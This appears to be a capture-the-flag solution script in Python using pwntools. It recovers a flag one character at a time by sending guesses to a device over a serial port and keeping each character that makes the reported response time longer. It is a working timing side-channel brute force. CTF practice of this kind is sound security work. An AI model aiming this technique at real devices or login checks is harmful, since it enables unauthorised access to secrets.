from pwn import *
import string

PORT = "/dev/ttyACM0"
BAUD = 115200

# Set debug level
#context.log_level = 'DEBUG'


#io = serialtube(PORT, baudrate=BAUD,convert_newlines=True)
#sleep(0.5)
#io.interactive()



def lol(guess):
	
	io = serialtube(PORT, baudrate=BAUD,convert_newlines=True)
	io.sendline(guess)

	fullresp = io.recvuntil(b'menu)').split(b'\n')

	for resp in fullresp:
		if b"taken:" in resp:
			res = resp.strip().decode().split()[2]
			res = int(res)
			return res

	io.close()
	return res

#print(lol(b"ZeroDa"))

def brrrr():
    flag = b'ZeroDays{O'
    charset = string.ascii_letters + string.digits + '{}_-!'
    prev_time = 1000  # Store the previous response time

    while True:
        for char in charset:
            guess = flag + char.encode()
            time_taken = lol(guess)
            sleep(0.3)

            if time_taken is None:  # Handle cases where lol() returns None
                continue

            print(f"{guess} took {time_taken}ms")

            if time_taken > prev_time:  # If response time increases, update flag
                flag += char.encode()
                prev_time = time_taken  # Update the reference time
                print(f"Flag updated: {flag.decode()}")
                break  # Restart loop with new flag


brrrr()
